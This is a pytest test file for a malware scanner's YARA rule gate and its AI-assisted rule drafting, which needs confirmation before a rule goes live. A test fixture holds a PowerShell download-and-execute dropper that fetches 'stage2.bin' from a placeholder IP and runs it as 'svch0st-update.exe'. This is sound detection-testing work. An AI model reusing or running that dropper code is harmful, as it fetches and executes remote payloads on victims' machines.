"""Rule gate + evolve: broad/slow/broken rules are rejected; a specific rule passes; activation needs consent."""

from __future__ import annotations

import json
from dataclasses import dataclass, field
from pathlib import Path

import pytest
from typer.testing import CliRunner

from guardscan import cli
from guardscan.ai import evolve as evo
from guardscan.db import Database
from guardscan.gate import run_gate
from guardscan.gate.checks import Target, static_problems
from guardscan.models import AiTriage, AiVerdict
from tests.conftest import scan
from tests.threats import J

META = (
    '    id = "{id}"\n    severity = "high"\n    category = "downloader"\n    description = "d"\n'
    '    action = "Quarantine"\n    platform = "any"\n'
)


def rule(name: str, strings: str, condition: str, rid: str = "EVO-T-1") -> str:
    return f"rule {name} {{\n  meta:\n{META.format(id=rid)}  strings:\n{strings}  condition:\n    {condition}\n}}\n"


SAMPLE = J(
    [
        "$wc = New-Object Net.Web",
        "Client\n$wc.DownloadFile('http://198.51.100.7/stage2.bin', ",
        '"$env:TEMP\\svch0st-update.exe")\nStart-Process "$env:TEMP\\svch0st-update.exe"\n',
    ]
)
GOOD = rule("stage2_dropper", '    $a = "svch0st-update.exe" nocase\n    $b = "stage2.bin"\n', "all of them")
BROAD = rule("broad_http", '    $a = "http"\n', "$a")


@pytest.fixture
def sample(tmp_path: Path) -> Path:
    path = tmp_path / "drop.ps1"
    path.write_text(SAMPLE)
    return path


def _target(path: Path) -> Target:
    import hashlib

    return Target(sha256=hashlib.sha256(path.read_bytes()).hexdigest(), path=str(path))


def _write(tmp_path: Path, name: str, text: str) -> Path:
    path = tmp_path / name
    path.write_text(text)
    return path


def test_good_rule_passes_every_check(tmp_path: Path, sample: Path) -> None:
    result = run_gate(_write(tmp_path, "good.yar", GOOD), [_target(sample)], None)
    assert result.passed, result
    assert {c.name for c in result.checks} == {
        "static_compile_meta_unique_atoms",
        "matches_every_target_sample",
        "no_matches_on_clean_corpus",
        "fast_enough",
        "compiles_with_active_rules",
    }


def test_broad_rule_fails_on_clean_corpus(tmp_path: Path, sample: Path) -> None:
    result = run_gate(_write(tmp_path, "broad.yar", BROAD), [_target(sample)], None)
    assert not result.passed
    failed = {c.name: c.detail for c in result.checks if c.outcome == "failed"}
    assert "no_matches_on_clean_corpus" in failed and "corpus_clean/" in failed["no_matches_on_clean_corpus"]


def test_rule_must_match_its_samples(tmp_path: Path, sample: Path) -> None:
    miss = rule("miss", '    $a = "definitely-not-in-sample"\n', "$a")
    result = run_gate(_write(tmp_path, "miss.yar", miss), [_target(sample)], None)
    assert [c.name for c in result.checks if c.outcome == "failed"] == ["matches_every_target_sample"]


def test_broken_rule_fails(tmp_path: Path) -> None:
    result = run_gate(_write(tmp_path, "bad.yar", "rule bad { condition: nope }"), [], None)
    assert not result.passed and "compile error" in next(c.detail for c in result.checks if c.name.startswith("static"))
    assert {c.name for c in result.checks if c.outcome == "skipped"} >= {
        "matches_every_target_sample",
        "no_matches_on_clean_corpus",
    }


def test_static_checks() -> None:
    assert static_problems(GOOD, None) == []
    weak = rule("w", '    $a = "ab"\n    $b = /x.y.z/\n    $c = { 4D ?? 5A 90 }\n', "any of them")
    assert len([p for p in static_problems(weak, None) if "longest literal" in p]) == 3
    assert any(
        "already used" in p for p in static_problems(rule("dup", '    $a = "abcdefgh"\n', "$a", rid="GS-COM-001"), None)
    )
    assert any("include/import" in p for p in static_problems('include "/etc/passwd"\n' + GOOD, None))
    assert any("missing meta" in p for p in static_problems('rule x { strings: $a = "abcdef" condition: $a }', None))


def test_draft_schema_and_rendering() -> None:
    draft = evo.RuleDraft(
        name="quote_test",
        description='says "hi" \\ bye',
        category="downloader",
        severity="high",
        strings=[
            evo.DraftString(id="$a", kind="text", value='C:\\x"y\nz'),
            evo.DraftString(id="$b", kind="regex", value="abcd/efgh"),
        ],
        condition="all of them",
    )
    text = evo.render_rule(draft, "GS-EVO-X-001", ["f" * 64])
    assert static_problems(text, None) == []
    assert 'description = "says \\"hi\\" \\\\ bye"' in text and "abcd\\/efgh" in text
    for bad in ("pe.number_of_sections > 1", "for any i in (1..#a) : (@a[i] < 10)", "$a and math.entropy(0, 1)"):
        with pytest.raises(ValueError, match="grammar"):
            evo.RuleDraft(
                name="abc",
                description="descr",
                category="downloader",
                severity="high",
                strings=[evo.DraftString(id="$a", kind="text", value="abcdef")],
                condition=bad,
            )


@dataclass
class FakeProvider:
    replies: list[str]
    name: str = "fake"
    model: str = "fake-1"
    remote: bool = False
    users: list[str] = field(default_factory=list)

    def complete(self, system: str, user: str, schema: dict[str, object]) -> str:
        self.users.append(user)
        return self.replies.pop(0)


def test_ai_draft_from_ai_confirmed_scan(tmp_path: Path, data_dir: Path, sample: Path) -> None:
    report = scan(sample.parent, data_dir)
    verdict = AiVerdict(
        verdict="malicious",
        confidence=0.9,
        behavior_summary="drops and runs",
        false_positive_likelihood="low",
        recommended_action="quarantine",
    )
    report = report.model_copy(
        update={"ai_triage": [AiTriage(path="drop.ps1", provider="f", model="m", verdict=verdict)]}
    )
    db = Database(data_dir / "guardscan.db")
    try:
        db.record_scan(report)
        scan_id, cands = evo.candidates(db, data_dir, None)
        assert scan_id == 1 and [c.path for c in cands] == ["drop.ps1"]
        draft = {
            "name": "stage2_dropper",
            "description": "Downloads stage2 and runs it from TEMP",
            "category": "downloader",
            "severity": "high",
            "condition": "all of them",
            "strings": [
                {"id": "$a", "kind": "text", "value": "svch0st-update.exe", "nocase": True},
                {"id": "$b", "kind": "text", "value": "stage2.bin"},
            ],
        }
        fake = FakeProvider(["not json", json.dumps(draft)])
        drafted = evo.draft_rule(fake, cands[0])
        assert len(fake.users) == 2 and "UNTRUSTED-" in fake.users[0]
        staged = evo.stage(data_dir, evo.render_rule(drafted, evo.next_rule_id(db), [cands[0].sha256]), drafted.name)
        assert staged.parent.name == "staging"
        gate = evo.gate_staged(data_dir, staged, [cands[0].target])
        assert gate.passed, gate
        active = evo.activate(db, data_dir, staged, gate)
        assert active == data_dir / "rules" / "custom" / "stage2_dropper.yar" and not staged.exists()
        rescanned = scan(sample.parent, data_dir)
        assert any(f.rule_id.startswith("GS-EVO-") for f in rescanned.findings())
    finally:
        db.close()


def test_cli_evolve_requires_confirmation(tmp_path: Path, sample: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    home = tmp_path / "home"
    good = _write(tmp_path, "good.yar", GOOD)
    runner = CliRunner()
    args = ["evolve", "--draft", str(good), "--target", str(sample), "--data-dir", str(home), "--ascii"]
    declined = runner.invoke(cli.app, args)
    assert declined.exit_code == 0, declined.output
    assert "Rule gate: PASSED" in declined.output and "not activated (no interactive terminal)" in declined.output
    assert (
        not list((home / "rules" / "custom").glob("*.yar")) and len(list((home / "rules" / "staging").iterdir())) == 1
    )

    monkeypatch.setattr(cli, "_confirm", lambda prompt: True)
    accepted = runner.invoke(cli.app, args)
    assert accepted.exit_code == 0 and "activated:" in accepted.output
    assert (home / "rules" / "custom" / "good.yar").is_file()

    broad = runner.invoke(
        cli.app,
        [
            "evolve",
            "--draft",
            str(_write(tmp_path, "broad.yar", BROAD)),
            "--target",
            str(sample),
            "--data-dir",
            str(home),
            "--ascii",
        ],
    )
    assert broad.exit_code == 1 and "Rule gate: REJECTED" in broad.output
    assert not (home / "rules" / "custom" / "broad.yar").exists()
    db = Database(home / "guardscan.db")
    try:
        actions = [r["action"] for r in db._query("SELECT action FROM rule_events ORDER BY id")]
    finally:
        db.close()
    assert actions == ["stage", "reject", "stage", "activate", "stage", "reject"]
    assert runner.invoke(cli.app, ["evolve", "--draft", str(good), "--data-dir", str(home)]).exit_code == 2
